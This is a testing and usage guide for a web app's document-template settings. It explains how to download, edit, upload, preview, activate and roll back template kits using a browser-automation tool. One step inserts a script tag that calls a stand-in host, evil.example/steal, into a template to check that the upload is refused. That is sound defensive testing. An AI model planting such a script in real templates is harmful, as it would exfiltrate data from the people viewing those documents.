# Settings: document templates

Settings → Document templates is how documents look: download the templates as a kit (a zip with a guide, the templates, sample documents and a `preview.html` that draws every sample from disk), upload an edited kit as a new version, preview any version on a real document, and activate one, roll back or reset to Standard. Every document page, Print and the server's PDF draw with the active version.

## Sub-features

- `kit-download` saves `<company>-documents.zip` and says its size.
- `kit-preview` opens the unzipped `preview.html` from `file://` and shows any sample, at screen or print size, with its data; a logo a template names from `theme/assets/` shows too.
- `bundle-upload` checks an uploaded kit and keeps it as a new version (`Uploaded as version N`), or refuses it naming the file and line, keeping nothing.
- `bundle-preview` draws any document of any job with one version, in a frame titled `<document>, drawn with version N`.
- `bundle-activate` makes a version the one documents use (owners and admins); `Roll back to version N` and `Reset to Standard` undo it. History (`/changes`) lists each.

## How to get to it (user POV)

- Choose `Settings` in the sidebar, then `Document templates` in the settings sections.
- Go to `/settings?section=document-templates`. The page loads on demand: wait for `Design your own`.

## Driving it with bt

Preconditions:

- Run started and healthy. `unzip`, `zip` and ImageMagick (`magick`) on the machine.
- Baseline: the sample data has one version, `Version 1` (`Sample look: the company name, headings and grand total in blue`), not active, so documents use Standard. In a browser-only run you are an owner, so `Activate` is offered; a member's view can't be shown here.

- **Open.** Run `bt goto /settings`, then `bt click --in "navigation:Settings sections" --role button --name "Document templates"` and `bt wait --text "Design your own"`. The cards are `In use` (`Your documents use Standard…`), `Design your own` (the kit's parts, `Download kit`, `What changed (optional)`, `Upload kit`) and `Versions`.
- **Download.** Run `bt download --role button --name "Download kit" --path document-templates/kit.zip`. It prints `saved acme-design-build-co-documents.zip as …`, and `bt text --text "Saved acme"` reads `Saved acme-design-build-co-documents.zip (… KB).`
- **Unzip.** In the evidence folder, `unzip document-templates/kit.zip -d document-templates/unzipped`. It holds one folder, `acme-design-build-co-documents/`.
- **Preview the kit.** Run `bt goto file://<absolute path>/acme-design-build-co-documents/preview.html`, then `bt click --in "navigation:Documents" --role link --name "Invoice 12-1" --nth 0`. `bt text --css "#doc-name"` reads `Invoice 12-1`, and the drawn document reads `Invoice`: `bt text --css "#doc >> internal:control=enter-frame >> .bt-doc-col .bd-kind"`. `bt click --role button --name "Print size"`, then `--name Data`; take a `bt screenshot` of each.
- **A Standard baseline.** Before uploading, `bt goto /invoices/inv-j12-1`, `bt click --in "group:View" --role button --name Document --exact` and `bt screenshot --frame "Invoice 12-1 - Deposit" --path document-templates/standard.png`.
- **Change the kit.** Copy the unzipped folder, and in its `theme/style.css` add `color: rgb(200, 30, 120);` to the `.budget-doc .bd-company { … }` rule. Zip the folder (`cd changed && zip -qr ../changed-kit.zip acme-design-build-co-documents`).
- **Upload.** Back in Settings → Document templates, `bt fill --label "What changed (optional)" --value "Company name in magenta"`, `bt upload --css 'input[type=file]' --file <absolute path>/changed-kit.zip` and `bt wait --text "Uploaded as version 2"`. `bt db documentBundles --fields number,note` lists versions 1 and 2, and `bt db bundleFiles --fields id` has one more record than before (only the stylesheet changed; the templates and Inter are shared).
- **The same again.** Upload `changed-kit.zip` a second time: `bt text --text "is exactly version"` reads `changed-kit.zip is exactly version 2, so nothing new was kept.`, and `bt db documentBundles` still has two versions.
- **Preview a version.** `bt click --in "listitem:Version 2" --role button --name Preview`, then `bt select --label Document --value "Invoice 12-1 · Deposit"` (`Job` is `2243 Lincoln - Remodel`). `bt screenshot --frame "Invoice 12-1, drawn with version 2" --path document-templates/preview-v2.png`. Count the colour: `magick preview-v2.png -fuzz 6% -fill black +opaque "rgb(200,30,120)" -fill white -opaque "rgb(200,30,120)" -format "%[fx:mean*w*h]" info:` is several hundred pixels (the company name); on `standard.png` it is 0.
- **Activate.** `bt click --in "listitem:Version 2" --role button --name Activate --exact` and `bt wait --text "version 2: on screen"`. Open `Invoice 12-1`'s Document view again and screenshot its frame: the name is magenta (count as above), and it still is after `bt reload`.
- **Reset.** In Settings, `bt click --role button --name "Reset to Standard"` and `bt wait --text "Your documents use Standard"`. The invoice's frame screenshot now differs from `standard.png` by 0 pixels: `magick a.png b.png -compose difference -composite -colorspace gray -threshold 0 -format "%[fx:round(mean*w*h)]" info:` prints `0`.
- **History.** `bt goto /changes`; `bt text` lists `Uploaded document templates version 2`, `Activated document templates version 2` and `Went back to the Standard document templates`.
- **A refused upload.** Copy the unzipped kit again, put `<script>fetch("https://evil.example/steal")</script>` before `</article>` in `documents/document.mustache`, zip it and upload it as above. `bt wait --text "wasn't uploaded"`; `bt text --role alert` reads `script-kit.zip wasn't uploaded, and nothing was kept: …` and `documents/document.mustache, line 85: has a <script>, …`. `bt db documentBundles` and `bt db bundleFiles` hold as many records as before, also after `bt reload`.
- **A logo.** Add `theme/assets/logo.png` (under 2 MB: `magick -size 420x420 xc: +noise Random logo.png` makes about 1 MB) and `<img class="logo" alt="Acme" src="../theme/assets/logo.png" style="width: 48px; height: 48px; float: left">` before `<div class="bd-company">` in the layout. Upload, preview: the logo is drawn (from this browser's stored copy, written in as `data:`). One over 2 MB is refused naming `theme/assets/logo.png`.
- **Roll back.** With version 3 active, `Roll back to version 2` makes version 2 active (`In use` says so).
- **Proof.** `bt screenshot --path document-templates/settings.png`, `bt snapshot --in main --path document-templates/settings.aria.txt` and `bt errors` (reads `none`).

## Gotchas

- The document is inside a frame: use `bt screenshot --frame "<title>"`, or the `internal:control=enter-frame` selector in `preview.html`.
- `bt goto` with a `file://` address doesn't wait for the app's sidebar; go back to the app with `bt goto /settings`.
- **Use my folder…** in `preview.html` opens the machine's folder picker, which a headless run can't answer. `npm run test:documents` covers it.
- The `Kit to upload` input is hidden behind the `Upload kit` button: drive it with `bt upload --css 'input[type=file]'`.
- `bt start --pdf`'s fake database holds fresh sample data, not this browser's versions, so its PDFs are Standard's whatever is active here. That a PDF draws with the active version is proven by `scripts/pdf.test.ts` (`npm run test:agent`).
- Members (not owners or admins) aren't offered Activate, Roll back or Reset, and the database refuses them; that needs `npm run dev:live` with a member's account, and `npm run test:db`.
